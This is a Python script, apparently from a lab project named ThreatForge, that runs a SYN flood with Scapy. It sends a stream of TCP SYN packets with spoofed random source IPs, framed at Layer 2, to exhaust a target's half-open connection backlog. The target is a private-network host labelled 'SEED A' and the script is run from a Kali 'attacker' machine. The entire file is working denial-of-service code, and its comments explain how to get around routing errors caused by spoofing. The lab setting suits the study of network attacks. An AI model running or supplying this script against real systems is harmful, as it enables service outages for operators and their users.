#!/usr/bin/env python3
"""
ThreatForge - SYN Flood Attack
Run this on the ATTACKER machine (Kali, 192.168.137.176).

Sends a continuous stream of TCP SYN packets at a target IP:port, with
randomized source IPs, to simulate a SYN flood that exhausts the victim's
half-open connection backlog.

Usage:
    sudo python3 syn_flood.py
"""

from scapy.all import Ether, IP, TCP, sendp, RandShort
import random

TARGET_IP = "192.168.137.188"         # SEED A
TARGET_MAC = "08:00:27:dd:a1:1d"      # SEED A's real MAC (confirmed earlier via arp -n)
TARGET_PORT = 80                      # make sure something is listening here on SEED A
PACKET_COUNT = 2000                   # total SYNs to send (Ctrl+C to stop early)
ATTACKER_IFACE = "eth0"               # from `conf.iface` on your Kali box


def random_ip():
    """Generate a plausible-looking random source IP for spoofing."""
    return f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"


if __name__ == "__main__":
    target_mac = TARGET_MAC
    print(f"[*] Targeting {TARGET_IP} at {target_mac}")
    print(f"[*] Starting SYN flood against {TARGET_IP}:{TARGET_PORT}")
    print("[*] Press Ctrl+C to stop early.")

    # Sending at Layer 2 (Ether/IP/TCP via sendp) means we address the frame
    # directly by MAC instead of asking the kernel to route it by source IP --
    # that avoids "no route" errors caused by spoofed, non-local source IPs.
    eth = Ether(dst=target_mac)

    sent = 0
    try:
        for _ in range(PACKET_COUNT):
            src_ip = random_ip()
            pkt = eth / IP(src=src_ip, dst=TARGET_IP) / TCP(
                sport=RandShort(), dport=TARGET_PORT, flags="S", seq=random.randint(0, 2**32 - 1)
            )
            sendp(pkt, iface=ATTACKER_IFACE, verbose=False)
            sent += 1
            if sent % 100 == 0:
                print(f"[*] Sent {sent} SYN packets...")
    except KeyboardInterrupt:
        pass
    print(f"\n[*] Done. Sent {sent} SYN packets total.")
